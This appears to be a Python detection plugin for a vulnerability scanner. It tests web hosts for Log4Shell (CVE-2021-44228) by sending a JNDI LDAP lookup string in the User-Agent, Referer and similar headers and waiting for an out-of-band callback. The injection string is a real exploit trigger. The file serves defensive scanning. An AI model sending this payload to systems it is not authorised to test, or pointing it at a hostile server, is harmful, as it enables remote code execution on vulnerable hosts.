"""CVE-2021-44228 (Log4Shell) — OOB-confirmed detection.

A JNDI canary pointing at the configured Interactsh/OAST server is placed in
common logged headers; a received callback confirms the vulnerability. The
canary URL is benign (no second-stage payload is hosted). When no OOB server
is configured the client is disabled and the plugin returns NO finding rather
than a fingerprint-only guess — OOB confirmation is required, so there are no
false positives.
"""
from common import http_client, interactsh, web_utils

ISSUE = "log4j_cve_2021_44228"
CVE = "CVE-2021-44228"
_HEADERS = ("User-Agent", "X-Api-Version", "Referer", "X-Forwarded-For")


def _payload(callback):
    return "${jndi:ldap://%s/a}" % callback


def run(asset, ports, config):
    client = config.get("_interactsh_client") or interactsh.InteractshClient(config)
    if not client.enabled:
        return {"issue_name": ISSUE, "issue_details": []}  # cannot confirm without OOB

    session = http_client.get_session(config)
    acc = http_client.RequestAccounting()
    for port in ports:
        base = "%s://%s:%s" % (web_utils.get_scheme(port), asset, port)
        callback = client.new_correlation_url()
        marker = _payload(callback)
        extra = dict((h, marker) for h in _HEADERS)
        headers = web_utils.build_headers(asset, extra)
        http_client.request(session, "GET", base + "/", acc, headers=headers)

    details = []
    if client.poll():
        details.append({
            "issue_result": "Log4Shell (CVE-2021-44228) confirmed via out-of-band JNDI callback.",
            "confidence": "high",
            "cve": CVE,
            "severity": "critical",
        })
    return {"issue_name": ISSUE, "issue_details": details}


if __name__ == "__main__":
    print(run("127.0.0.1", [8080], {"http": {}, "interactsh": {"enabled": False}}))
